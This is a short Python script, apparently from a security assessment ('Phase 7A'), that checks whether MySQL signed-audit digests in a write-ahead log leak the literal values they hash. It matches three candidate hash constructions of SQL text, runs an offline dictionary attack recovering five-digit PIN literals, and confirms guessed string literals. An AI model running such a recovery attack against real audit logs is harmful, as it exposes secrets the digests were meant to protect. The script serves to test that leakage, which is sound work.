"""Phase 7A: do MySQL signed-audit digests (wire_hash / statement_digest) commit to literal values
in a way that an offline dictionary can recover? Reads the WAL only; prints raw matches."""
import hashlib, json, sys
wal = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
digests = {}
for r in wal:
    p = r["payload"] if isinstance(r["payload"], dict) else {}
    for k in ("wire_hash", "statement_digest", "decision_digest"):
        if p.get(k):
            digests.setdefault(p[k], []).append((p.get("event_type"), k, p.get("session_id")))
def frame(sql, seq=0):
    body = b"\x03" + sql.encode()
    return len(body).to_bytes(3, "little") + bytes([seq]) + body
def candidates(sql):
    yield "sha256(sql.trim())", hashlib.sha256(sql.strip().encode()).hexdigest()
    yield "sha256(0x03||sql)", hashlib.sha256(b"\x03" + sql.encode()).hexdigest()
    yield "sha256(header||0x03||sql)", hashlib.sha256(frame(sql)).hexdigest()
probe = __import__("runpy").run_path(sys.argv[2])["QUERIES"] if len(sys.argv) > 2 else []
print("== which digest construction matches each probe SQL exactly")
for name, sql in probe:
    for label, h in candidates(sql):
        if h in digests:
            print(f"MATCH {name} {label} {h} -> {digests[h]}")
print("== offline dictionary attack on PIN query 'SELECT id FROM t7a WHERE id = <n>' n in 0..99999")
for n in range(100000):
    sql = f"SELECT id FROM t7a WHERE id = {n}"
    for label, h in candidates(sql):
        if h in digests:
            print(f"RECOVERED n={n} via {label} {h} -> {digests[h]}")
print("== offline confirmation of multi-statement literal")
for guess in ["LEAK_MULTI_6A", "LEAK_MULTI_7A", "LEAK_MULTI_8A"]:
    sql = f"SELECT 1; SELECT '{guess}'"
    for label, h in candidates(sql):
        if h in digests:
            print(f"CONFIRMED guess={guess} via {label} {h} -> {digests[h]}")
